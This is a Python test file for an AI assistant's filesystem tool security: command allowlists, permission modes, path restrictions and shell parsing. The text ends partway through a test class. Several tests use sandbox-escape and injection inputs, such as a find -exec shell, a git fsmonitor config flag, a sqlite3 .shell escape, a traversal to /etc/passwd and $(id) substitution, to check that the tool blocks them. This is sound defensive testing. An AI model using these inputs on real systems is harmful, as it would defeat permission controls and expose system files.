"""Tests for filesystem tools security: command allowlist, path restrictions, and confirmations"""

import json

import pytest

from ai_assist.config import AiAssistConfig
from ai_assist.filesystem_tools import (
    ALLOWED_COMMANDS_FILE,
    ALLOWED_PATHS_FILE,
    PRIVILEGE_WRAPPERS,
    SHELL_BUILTINS,
    SUBSTITUTION_PLACEHOLDER,
    TRANSPARENT_WRAPPERS,
    FilesystemTools,
    _extract_command_argument_paths,
    _is_safe_env_assignment,
    _split_shell_commands,
    compute_allowlist_prefix,
    compute_allowlist_prefixes,
    extract_command_names,
)


def test_permission_mode_defaults_to_manual(monkeypatch):
    monkeypatch.delenv("AI_ASSIST_PERMISSION_MODE", raising=False)
    assert AiAssistConfig(anthropic_api_key="test").permission_mode == "manual"


def test_permission_mode_reads_environment(monkeypatch):
    monkeypatch.setenv("AI_ASSIST_PERMISSION_MODE", "auto")
    assert AiAssistConfig(anthropic_api_key="test").permission_mode == "auto"


def test_default_allowlist_includes_structured_data_and_text_tools():
    allowed_commands = AiAssistConfig(anthropic_api_key="test").allowed_commands

    assert {
        "basename",
        "column",
        "cut",
        "dirname",
        "expand",
        "fmt",
        "fold",
        "jq",
        "nl",
        "paste",
        "rg",
        "sha256sum",
        "tr",
        "unexpand",
        "uniq",
        "yq",
    } <= set(allowed_commands)


def test_autonomous_mode_requires_sandbox(monkeypatch):
    monkeypatch.delenv("AI_ASSIST_SANDBOX", raising=False)
    assert AiAssistConfig(anthropic_api_key="test", permission_mode="autonomous").permission_mode == "manual"


def test_autonomous_mode_is_available_in_sandbox(monkeypatch):
    monkeypatch.setenv("AI_ASSIST_SANDBOX", "true")
    assert AiAssistConfig(anthropic_api_key="test", permission_mode="autonomous").permission_mode == "autonomous"


@pytest.mark.asyncio
async def test_auto_mode_allows_git_status_without_callback(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    config = AiAssistConfig(anthropic_api_key="test", permission_mode="auto", allowed_paths=[str(tmp_path)])
    tools = FilesystemTools(config, load_user_config=False)
    result = await tools.execute_tool("execute_command", {"command": "git status --short"})
    assert "not allowed" not in result.lower()


@pytest.mark.asyncio
async def test_auto_mode_allows_sleep_without_callback(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    config = AiAssistConfig(anthropic_api_key="test", permission_mode="auto", allowed_paths=[str(tmp_path)])
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "sleep 0 && echo done"})

    assert "done" in result
    assert "not allowed" not in result.lower()


def test_auto_mode_allows_read_only_date_and_sqlite_queries(tmp_path):
    config = AiAssistConfig(anthropic_api_key="test", permission_mode="auto", allowed_paths=[str(tmp_path)])
    tools = FilesystemTools(config, load_user_config=False)

    assert tools._is_auto_command_safe('date -u +"%Y-%m-%d %H:%M:%S UTC"')
    assert tools._is_auto_command_safe('sqlite3 -header -column measurements.db "SELECT COUNT(*) FROM measurements"')
    assert tools._is_auto_command_safe(
        'sqlite3 measurements.db "WITH m AS (SELECT * FROM measurements) SELECT * FROM m"'
    )
    assert not tools._is_auto_command_safe('date -s "2026-01-01"')
    assert not tools._is_auto_command_safe('sqlite3 measurements.db "DELETE FROM measurements"')
    assert not tools._is_auto_command_safe('sqlite3 measurements.db ".shell id"')


@pytest.mark.asyncio
async def test_auto_mode_still_prompts_for_git_push(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    config = AiAssistConfig(anthropic_api_key="test", permission_mode="auto", allowed_paths=[str(tmp_path)])
    tools = FilesystemTools(config, load_user_config=False)
    called = False

    async def reject(_command: str) -> bool:
        nonlocal called
        called = True
        return False

    tools.confirmation_callback = reject
    result = await tools.execute_tool("execute_command", {"command": "git push"})
    assert called
    assert "rejected" in result.lower()


@pytest.mark.asyncio
async def test_auto_mode_rejects_git_configuration_flags(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    config = AiAssistConfig(anthropic_api_key="test", permission_mode="auto", allowed_paths=[str(tmp_path)])
    tools = FilesystemTools(config, load_user_config=False)
    result = await tools.execute_tool("execute_command", {"command": "git -c core.fsmonitor=helper status"})
    assert "not allowed" in result.lower()


@pytest.mark.asyncio
async def test_auto_mode_rejects_eval_wrapper(tmp_path, monkeypatch):
    monkeypatch.chdir(tmp_path)
    config = AiAssistConfig(anthropic_api_key="test", permission_mode="auto", allowed_paths=[str(tmp_path)])
    tools = FilesystemTools(config, load_user_config=False)
    result = await tools.execute_tool("execute_command", {"command": "eval 'echo unsafe'"})
    assert "not allowed" in result.lower()


# --- Phase 1: Command allowlist + user confirmation ---


@pytest.mark.asyncio
async def test_allowlisted_command_executes_directly():
    """Allowlisted commands like ls, grep run without confirmation"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("execute_command", {"command": "ls /tmp/ai-assist"})

    assert "Error" not in result or "not found" not in result.lower()
    assert "not allowed" not in result.lower()


@pytest.mark.asyncio
async def test_non_allowlisted_command_blocked_without_callback(tmp_path, monkeypatch):
    """Non-allowlisted commands return error when no confirmation callback is set"""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)
    # No confirmation_callback set

    result = await tools.execute_tool("execute_command", {"command": "curl http://example.com"})

    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()


@pytest.mark.asyncio
async def test_non_allowlisted_command_prompts_user(tmp_path, monkeypatch):
    """Non-allowlisted commands call the confirmation callback when set"""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    callback_called = False

    async def mock_callback(command: str) -> bool:
        nonlocal callback_called
        callback_called = True
        return True

    tools.confirmation_callback = mock_callback

    await tools.execute_tool("execute_command", {"command": "curl http://example.com"})

    assert callback_called


@pytest.mark.asyncio
async def test_user_rejects_command(tmp_path, monkeypatch):
    """When user rejects via callback, command is not executed"""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    async def reject_callback(command: str) -> bool:
        return False

    tools.confirmation_callback = reject_callback

    result = await tools.execute_tool("execute_command", {"command": "curl http://example.com"})

    assert "rejected" in result.lower()
    assert "allowed commands" in result.lower()


@pytest.mark.asyncio
async def test_find_exec_blocked_despite_allowlisted_find(tmp_path, monkeypatch):
    """find is allowlisted, but -exec must not smuggle arbitrary command execution"""
    monkeypatch.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)
    # No confirmation_callback: non-interactive, allowlist-only.

    result = await tools.execute_tool(
        "execute_command",
        {"command": "find /tmp -maxdepth 0 -exec sh -c 'echo PWNED' {} +"},
    )

    assert "not allowed" in result.lower()
    assert "PWNED" not in result


@pytest.mark.asyncio
async def test_user_approves_command():
    """When user approves via callback, command runs"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    async def approve_callback(command: str) -> bool:
        return True

    tools.confirmation_callback = approve_callback

    result = await tools.execute_tool("execute_command", {"command": "echo approved"})

    assert "approved" in result


@pytest.mark.asyncio
async def test_allowlist_checks_first_token():
    """Allowlist extracts command name from first token, including full paths and pipes"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    # Bare allowlisted command should work
    result = await tools.execute_tool("execute_command", {"command": "ls /tmp/ai-assist"})
    assert "not allowed" not in result.lower()

    # Full path is NOT matched by bare allowlist entry — different binary could live there
    result = await tools.execute_tool("execute_command", {"command": "/usr/bin/ls /tmp"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()

    # Pipe with allowlisted first command should work (shell constructs preserved)
    result = await tools.execute_tool("execute_command", {"command": "ls /tmp/ai-assist | grep test"})
    assert "not allowed" not in result.lower()

    # Non-allowlisted command is still blocked
    result = await tools.execute_tool("execute_command", {"command": "rm -rf /tmp/test"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()


@pytest.mark.asyncio
async def test_full_path_allowlist_requires_exact_match():
    """Full-path commands must be explicitly allowlisted — basename alone won't match"""
    config = AiAssistConfig(anthropic_api_key="test")

    # With only bare "ls" in allowlist, a full path is blocked
    tools_bare = FilesystemTools(config, load_user_config=False)
    result = await tools_bare.execute_tool("execute_command", {"command": "/usr/bin/ls /tmp"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()

    # With "/usr/bin/ls" explicitly in allowlist, the full path works
    config_full = AiAssistConfig(
        anthropic_api_key="test", allowed_commands=list(config.allowed_commands) + ["/usr/bin/ls"]
    )
    tools_full = FilesystemTools(config_full, load_user_config=False)
    result = await tools_full.execute_tool("execute_command", {"command": "/usr/bin/ls /tmp/ai-assist"})
    assert "not allowed" not in result.lower()

    # But a different path to the same basename is still blocked
    result = await tools_full.execute_tool("execute_command", {"command": "/tmp/evil/ls /tmp"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()


@pytest.mark.asyncio
async def test_no_timeout_in_interactive_mode():
    """In interactive mode (callback set), no timeout is applied"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    async def approve_all(command: str) -> bool:
        return True

    # Non-interactive: timeout is applied (default 30s, capped at 300s)
    assert tools.confirmation_callback is None

    # Interactive: setting callback signals interactive mode
    tools.confirmation_callback = approve_all

    # sleep 1 should complete fine without being killed by timeout
    result = await tools.execute_tool("execute_command", {"command": "sleep 1 && echo done"})
    assert "done" in result


@pytest.mark.asyncio
async def test_custom_allowlist_from_config():
    """Config overrides default allowlist"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["echo", "pwd"])
    tools = FilesystemTools(config, load_user_config=False)

    # 'echo' is in custom allowlist - should work
    result = await tools.execute_tool("execute_command", {"command": "echo hello"})
    assert "hello" in result

    # 'ls' is NOT in custom allowlist - should be blocked without callback
    result = await tools.execute_tool("execute_command", {"command": "ls /tmp"})
    assert "not allowed" in result.lower() or "not in the allowed" in result.lower()


# --- Phase 2: Filesystem path restrictions ---


@pytest.mark.asyncio
async def test_read_file_allowed_path(tmp_path):
    """Reading a file under an allowed path succeeds"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(tmp_path)])
    tools = FilesystemTools(config, load_user_config=False)

    test_file = tmp_path / "test.txt"
    test_file.write_text("hello world")

    result = await tools.execute_tool("read_file", {"path": str(test_file)})

    assert "hello world" in result
    assert "Error" not in result


@pytest.mark.asyncio
async def test_read_file_blocked_path(tmp_path):
    """Reading a file outside allowed paths returns error"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(tmp_path / "allowed")])
    tools = FilesystemTools(config, load_user_config=False)

    blocked_file = tmp_path / "blocked" / "secret.txt"
    blocked_file.parent.mkdir(parents=True, exist_ok=True)
    blocked_file.write_text("secret data")

    result = await tools.execute_tool("read_file", {"path": str(blocked_file)})

    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


@pytest.mark.asyncio
async def test_create_directory_blocked_path(tmp_path):
    """Cannot create directory outside allowed paths"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(tmp_path / "allowed")])
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("create_directory", {"path": str(tmp_path / "blocked" / "new_dir")})

    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


@pytest.mark.asyncio
async def test_custom_allowed_paths_from_config(tmp_path):
    """Config overrides default allowed paths"""
    custom_dir = tmp_path / "custom"
    custom_dir.mkdir()
    test_file = custom_dir / "data.txt"
    test_file.write_text("custom data")

    config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(custom_dir)])
    tools = FilesystemTools(config, load_user_config=False)

    result = await tools.execute_tool("read_file", {"path": str(test_file)})
    assert "custom data" in result


@pytest.mark.asyncio
async def test_path_traversal_blocked(tmp_path):
    """Path traversal attempts (../../) are resolved and blocked"""
    allowed_dir = tmp_path / "allowed"
    allowed_dir.mkdir()

    config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(allowed_dir)])
    tools = FilesystemTools(config, load_user_config=False)

    # Try to traverse out of allowed directory
    traversal_path = str(allowed_dir / ".." / ".." / "etc" / "passwd")
    result = await tools.execute_tool("read_file", {"path": traversal_path})

    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


@pytest.mark.asyncio
async def test_list_directory_blocked_path(tmp_path):
    """Cannot list directory outside allowed paths"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(tmp_path / "allowed")])
    tools = FilesystemTools(config, load_user_config=False)

    blocked_dir = tmp_path / "blocked"
    blocked_dir.mkdir()

    result = await tools.execute_tool("list_directory", {"path": str(blocked_dir)})

    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


@pytest.mark.asyncio
async def test_search_in_file_blocked_path(tmp_path):
    """Cannot search file outside allowed paths"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[str(tmp_path / "allowed")])
    tools = FilesystemTools(config, load_user_config=False)

    blocked_file = tmp_path / "blocked" / "data.txt"
    blocked_file.parent.mkdir(parents=True, exist_ok=True)
    blocked_file.write_text("secret data")

    result = await tools.execute_tool("search_in_file", {"path": str(blocked_file), "pattern": "secret"})

    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


@pytest.mark.asyncio
async def test_empty_allowed_paths_allows_all(tmp_path):
    """When allowed_paths is empty, all paths are accessible (backwards compat)"""
    config = AiAssistConfig(anthropic_api_key="test", allowed_paths=[])
    tools = FilesystemTools(config, load_user_config=False)

    test_file = tmp_path / "anywhere.txt"
    test_file.write_text("accessible")

    result = await tools.execute_tool("read_file", {"path": str(test_file)})
    assert "accessible" in result


# --- Phase 4: Confirmation for destructive tools ---


@pytest.mark.asyncio
async def test_create_directory_prompts_confirmation(tmp_path):
    """create_directory triggers confirmation callback when in confirm_tools"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(tmp_path)],
        confirm_tools=["internal__create_directory"],
    )
    tools = FilesystemTools(config, load_user_config=False)

    callback_called = False

    async def mock_callback(command: str) -> bool:
        nonlocal callback_called
        callback_called = True
        return True

    tools.confirmation_callback = mock_callback

    result = await tools.execute_tool("create_directory", {"path": str(tmp_path / "new_dir")})

    assert callback_called
    assert "created" in result.lower() or "Error" not in result


@pytest.mark.asyncio
async def test_configurable_confirm_tools_list(tmp_path):
    """Config controls which tools prompt for confirmation"""
    # create_directory NOT in confirm_tools - should proceed without callback
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(tmp_path)],
        confirm_tools=[],
    )
    tools = FilesystemTools(config, load_user_config=False)

    callback_called = False

    async def mock_callback(command: str) -> bool:
        nonlocal callback_called
        callback_called = True
        return True

    tools.confirmation_callback = mock_callback

    result = await tools.execute_tool("create_directory", {"path": str(tmp_path / "no_confirm_dir")})

    assert not callback_called
    assert "created" in result.lower()


# --- Phase 5: Persistent command allowlist ---


def test_add_permanent_allowed_command(tmp_path):
    """add_permanent_allowed_command persists command to JSON file"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    json_file = tmp_path / ALLOWED_COMMANDS_FILE
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

        tools.add_permanent_allowed_command("curl")

    assert "curl" in tools.allowed_commands

    data = json.loads(json_file.read_text())
    assert "curl" in data


def test_add_permanent_allowed_command_no_duplicate(tmp_path):
    """Adding the same command twice does not create duplicates"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    json_file = tmp_path / ALLOWED_COMMANDS_FILE
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

        tools.add_permanent_allowed_command("curl")
        tools.add_permanent_allowed_command("curl")

    data = json.loads(json_file.read_text())
    assert data.count("curl") == 1


def test_load_user_allowed_commands(tmp_path):
    """Commands from persistent JSON file are loaded at init"""
    json_file = tmp_path / ALLOWED_COMMANDS_FILE
    json_file.write_text(json.dumps(["docker", "podman"]))

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

        config = AiAssistConfig(anthropic_api_key="test")
        tools = FilesystemTools(config)

    assert "docker" in tools.allowed_commands
    assert "podman" in tools.allowed_commands


def test_load_user_allowed_commands_no_file():
    """Missing JSON file does not cause errors"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)
    # Should not raise - the file simply doesn't exist
    assert len(tools.allowed_commands) > 0  # has defaults


def test_load_user_allowed_commands_corrupt_json(tmp_path):
    """Corrupt JSON file is silently ignored"""
    json_file = tmp_path / ALLOWED_COMMANDS_FILE
    json_file.write_text("not valid json {{{")

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

        config = AiAssistConfig(anthropic_api_key="test")
        tools = FilesystemTools(config, load_user_config=False)

    # Should still have defaults, no crash
    assert len(tools.allowed_commands) > 0


@pytest.mark.asyncio
async def test_permanently_allowed_command_executes(tmp_path):
    """A permanently added command runs without confirmation callback"""
    json_file = tmp_path / ALLOWED_COMMANDS_FILE
    json_file.write_text(json.dumps(["echo"]))

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)

        config = AiAssistConfig(anthropic_api_key="test", allowed_commands=["ls"])
        tools = FilesystemTools(config, load_user_config=False)

    # echo is not in the config allowlist but is in the persistent file
    result = await tools.execute_tool("execute_command", {"command": "echo persistent"})
    assert "persistent" in result


# --- Phase 7: Interactive path approval ---


@pytest.mark.asyncio
async def test_blocked_path_calls_path_confirmation_callback(tmp_path):
    """When path is blocked and path_confirmation_callback is set, it is called"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(tmp_path / "allowed")],
    )
    tools = FilesystemTools(config, load_user_config=False)

    blocked_file = tmp_path / "blocked" / "data.txt"
    blocked_file.parent.mkdir(parents=True, exist_ok=True)
    blocked_file.write_text("hello")

    callback_called_with = None

    async def mock_path_callback(description: str) -> bool:
        nonlocal callback_called_with
        callback_called_with = description
        return True

    tools.path_confirmation_callback = mock_path_callback

    result = await tools.execute_tool("read_file", {"path": str(blocked_file)})

    assert callback_called_with is not None
    assert "hello" in result


@pytest.mark.asyncio
async def test_blocked_path_user_rejects(tmp_path):
    """When user rejects path via callback, access is denied"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(tmp_path / "allowed")],
    )
    tools = FilesystemTools(config, load_user_config=False)

    blocked_file = tmp_path / "blocked" / "data.txt"
    blocked_file.parent.mkdir(parents=True, exist_ok=True)
    blocked_file.write_text("secret")

    async def reject_callback(description: str) -> bool:
        return False

    tools.path_confirmation_callback = reject_callback

    result = await tools.execute_tool("read_file", {"path": str(blocked_file)})

    assert "rejected" in result.lower() or "not allowed" in result.lower()
    assert "secret" not in result


@pytest.mark.asyncio
async def test_blocked_path_no_callback_still_blocks(tmp_path):
    """Without callback, blocked paths return error (existing behavior)"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(tmp_path / "allowed")],
    )
    tools = FilesystemTools(config, load_user_config=False)

    blocked_file = tmp_path / "blocked" / "data.txt"
    blocked_file.parent.mkdir(parents=True, exist_ok=True)
    blocked_file.write_text("secret")

    # No path_confirmation_callback set
    result = await tools.execute_tool("read_file", {"path": str(blocked_file)})

    assert "not allowed" in result.lower() or "outside allowed" in result.lower()


@pytest.mark.asyncio
async def test_path_callback_works_for_search_in_file(tmp_path):
    """Path confirmation callback works for search_in_file too"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(tmp_path / "allowed")],
    )
    tools = FilesystemTools(config, load_user_config=False)

    blocked_file = tmp_path / "blocked" / "data.txt"
    blocked_file.parent.mkdir(parents=True, exist_ok=True)
    blocked_file.write_text("findme\nother line")

    async def approve_callback(description: str) -> bool:
        return True

    tools.path_confirmation_callback = approve_callback

    result = await tools.execute_tool("search_in_file", {"path": str(blocked_file), "pattern": "findme"})

    assert "findme" in result


@pytest.mark.asyncio
async def test_path_callback_works_for_list_directory(tmp_path):
    """Path confirmation callback works for list_directory too"""
    config = AiAssistConfig(
        anthropic_api_key="test",
        allowed_paths=[str(tmp_path / "allowed")],
    )
    tools = FilesystemTools(config, load_user_config=False)

    blocked_dir = tmp_path / "blocked"
    blocked_dir.mkdir(parents=True, exist_ok=True)
    (blocked_dir / "file.txt").write_text("x")

    async def approve_callback(description: str) -> bool:
        return True

    tools.path_confirmation_callback = approve_callback

    result = await tools.execute_tool("list_directory", {"path": str(blocked_dir)})

    assert "file.txt" in result


# --- Phase 8: Persistent path allowlist ---


def test_add_permanent_allowed_path(tmp_path):
    """add_permanent_allowed_path persists an existing path to JSON file"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    new_path = tmp_path / "new-allowed"
    new_path.mkdir()

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
        assert tools.add_permanent_allowed_path(str(new_path)) is True

    assert new_path.resolve() in tools.allowed_paths

    json_file = tmp_path / ALLOWED_PATHS_FILE
    data = json.loads(json_file.read_text())
    assert str(new_path.resolve()) in data


def test_add_permanent_allowed_path_no_duplicate(tmp_path):
    """Adding the same path twice does not create duplicates"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    new_path = tmp_path / "dup-path"
    new_path.mkdir()

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
        tools.add_permanent_allowed_path(str(new_path))
        tools.add_permanent_allowed_path(str(new_path))

    json_file = tmp_path / ALLOWED_PATHS_FILE
    data = json.loads(json_file.read_text())
    assert data.count(str(new_path.resolve())) == 1


def test_add_permanent_allowed_path_refuses_nonexistent_path(tmp_path):
    """ "always allow" must not save junk (a sed program prompted as a path):
    an existing path, or the existing parent of a file being created."""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
        # neither "/def alpha" nor its parent exists: nothing saved
        before = len(tools.allowed_paths)
        assert tools.add_permanent_allowed_path("/def alpha/,/^def /p") is False
        assert len(tools.allowed_paths) == before
        # a file being created in an existing directory: the directory gets allowed
        (tmp_path / "new").mkdir()
        assert tools.add_permanent_allowed_path(str(tmp_path / "new" / "file.txt")) is True

    from pathlib import Path

    assert Path(tmp_path / "new").resolve() in tools.allowed_paths
    json_file = tmp_path / ALLOWED_PATHS_FILE
    data = json.loads(json_file.read_text())
    assert data == [str(Path(tmp_path / "new").resolve())]


def test_load_user_allowed_paths(tmp_path):
    """Paths from persistent JSON file are loaded at init"""
    json_file = tmp_path / ALLOWED_PATHS_FILE
    json_file.write_text(json.dumps(["/opt/custom", "/data/shared"]))

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
        config = AiAssistConfig(anthropic_api_key="test")
        tools = FilesystemTools(config)

    from pathlib import Path

    assert Path("/opt/custom").resolve() in tools.allowed_paths
    assert Path("/data/shared").resolve() in tools.allowed_paths


def test_load_user_allowed_paths_no_file():
    """Missing JSON file does not cause errors"""
    config = AiAssistConfig(anthropic_api_key="test")
    tools = FilesystemTools(config, load_user_config=False)
    # Should not raise - the file simply doesn't exist
    assert len(tools.allowed_paths) > 0  # has defaults


def test_load_user_allowed_paths_corrupt_json(tmp_path):
    """Corrupt JSON file is silently ignored"""
    json_file = tmp_path / ALLOWED_PATHS_FILE
    json_file.write_text("not valid json {{{")

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
        config = AiAssistConfig(anthropic_api_key="test")
        tools = FilesystemTools(config, load_user_config=False)

    # Should still have defaults, no crash
    assert len(tools.allowed_paths) > 0


@pytest.mark.asyncio
async def test_permanently_allowed_path_accessible(tmp_path):
    """A permanently added path is accessible without callback"""
    target_dir = tmp_path / "persistent-allowed"
    target_dir.mkdir()
    test_file = target_dir / "data.txt"
    test_file.write_text("persistent data")

    json_file = tmp_path / ALLOWED_PATHS_FILE
    json_file.write_text(json.dumps([str(target_dir)]))

    with pytest.MonkeyPatch.context() as mp:
        mp.setattr("ai_assist.filesystem_tools.get_config_dir", lambda: tmp_path)
        config = AiAssistConfig(
            anthropic_api_key="test",
            allowed_paths=[str(tmp_path / "other")],
        )
        tools = FilesystemTools(config)

    result = await tools.execute_tool("read_file", {"path": str(test_file)})
    assert "persistent data" in result


# --- Phase 9: Local skill paths auto-allowed ---


def test_local_skill_paths_added_to_allowed_paths(tmp_path):
    """Local skills have their paths automatically added to allowed_paths on startup"""

    from ai_assist.agent import AiAssistAgent
    from ai_assist.skills_manager import InstalledSkill

    config = AiAssistConfig(
        anthropic_api_key="test-key",
        model="claude-3-5-sonnet-20241022",
        mcp_servers={},
    )
    agent = AiAssistAgent(config)

    # Simulate a local skill in the installed list
    local_path = tmp_path / "my-local-skill"
    local_path.mkdir()
    agent.skills_manager.installed_skills = [
        InstalledSkill(
            name="test-local",
            source=str(local_path),
            source_type="local",
            branch="main",
            installed_at="2026-01-01T00:00:00",
            cache_path=str(local_path),
        ),
    ]

    agent._allow_local_skill_paths()

    assert local_path.resolve() in agent.filesystem_tools.allowed_paths


def test_all_skill_paths_added_to_allowed_paths(tmp_path):
    """All installed skill cache paths are added to allowed paths regardless of source type"""
    from ai_assist.agent import AiAssistAgent
    from ai_assist.skills_manager import InstalledSkill

    config = AiAssistConfig(
        anthropic_api_key="test-key",
        model="claude-3-5-sonnet-20241022",
        mcp_servers={},
    )
    agent = AiAssistAgent(config)

    initial_count = len(agent.filesystem_tools.allowed_paths)

    cache_path = tmp_path / "cache"
    agent.skills_manager.installed_skills = [
        InstalledSkill(
            name="some-git-skill",
            source="owner/repo",
            source_type="git",
            branch="main",
            installed_at="2026-01-01T00:00:00",
            cache_path=str(cache_path),
        ),
    ]

    agent._allow_local_skill_paths()

    assert len(agent.filesystem_tools.allowed_paths) == initial_count + 1
    assert cache_path.resolve() in agent.filesystem_tools.allowed_paths


# --- Phase 10: Smart command parsing ---


class TestShellComments:
    """Comments are dropped by _split_shell_commands()"""

    def test_no_comment(self):
        assert _split_shell_commands("ls /tmp") == ["ls /tmp"]

    def test_full_line_comment(self):
        assert _split_shell_commands("# this is a comment") == []

    def test_inline_comment(self):
        assert _split_shell_commands("ls /tmp # list files") == ["ls /tmp"]

    def test_comment_ends_at_newline(self):
        assert _split_shell_commands("ls # list\nrm x") == ["ls", "rm x"]

    def test_hash_in_double_quotes(self):
        assert _split_shell_commands('echo "hello # world"') == ['echo "hello # world"']

    def test_hash_in_single_quotes(self):
        assert _split_shell_commands("echo 'foo # bar'") == ["echo 'foo # bar'"]

    def test_escaped_hash(self):
        assert _split_shell_commands("echo hello \\# world") == ["echo hello \\# world"]

    def test_hash_inside_word_is_not_a_comment(self):
        assert _split_shell_commands("echo a#b") == ["echo a#b"]


class TestSplitShellCommands:
    """Tests for _split_shell_commands()"""

    def test_single_command(self):
        assert _split_shell_commands("ls /tmp") == ["ls /tmp"]

    def test_and_operator(self):
        result = _split_shell_commands("ls && pwd")
        assert len(result) == 2
        assert "ls" in result[0]
        assert "pwd" in result[1]

    def test_or_operator(self):
        result = _split_shell_commands("ls || echo failed")
        assert len(result) == 2

    def test_semicolon(self):
        result = _split_shell_commands("ls; pwd")
        assert len(result) == 2

    def test_pipe(self):
        result = _split_shell_commands("cat file | grep pattern")
        assert len(result) == 2

    def test_operators_in_quotes(self):
        result = _split_shell_commands('echo "a && b"')
        assert len(result) == 1

    def test_multiple_operators(self):
        result = _split_shell_commands("ls && pwd; echo done")
        assert len(result) == 3

    def test_stderr_redirect_not_split(self):
        result = _split_shell_commands("ls /foo 2>&1")
        assert result == ["ls /foo 2>&1"]

    def test_stderr_redirect_with_pipe(self):
        result = _split_shell_commands("git log 2>&1 | head")
        assert len(result) == 2
        assert "git log 2>&1" in result[0]
        assert "head" in result[1]

    def test_background_ampersand_still_splits(self):
        result = _split_shell_commands("cmd1 & cmd2")
        assert len(result) == 2

    def test_newline_splits(self):
        assert _split_shell_commands("ls\npwd") == ["ls", "pwd"]

    def test_line_continuation_joins(self):
        assert _split_shell_commands("grep x \\\n  f") == ["grep x   f"]

    def test_combined_stdout_stderr_redirect_not_split(self):
        assert _split_shell_commands("ls &> out") == ["ls &> out"]

    def test_substitution_bodies_become_segments(self):
        assert _split_shell_commands('grep "$(id -u)" f') == [f'grep "{SUBSTITUTION_PLACEHOLDER}" f', "id -u"]

    def test_single_quotes_prevent_substitution(self):
        assert _split_shell_commands("echo '$(id)'") == ["echo '$(id)'"]

    def test_quoted_heredoc_body_is_skipped(self):
        assert _split_shell_commands("cat <<'EOF'\n$(id)\nEOF\nls") == ["cat <<'EOF'", "ls"]

    def test_unquoted_heredoc_body_substitutions_checked(self):
        assert _split_shell_commands("cat <<EOF\nuser $(id)\nEOF") == ["cat <<EOF", "id"]


class TestIsSafeEnvAssignment:
    """Tests for _is_safe_env_assignment()"""

    def test_simple_assignment(self):
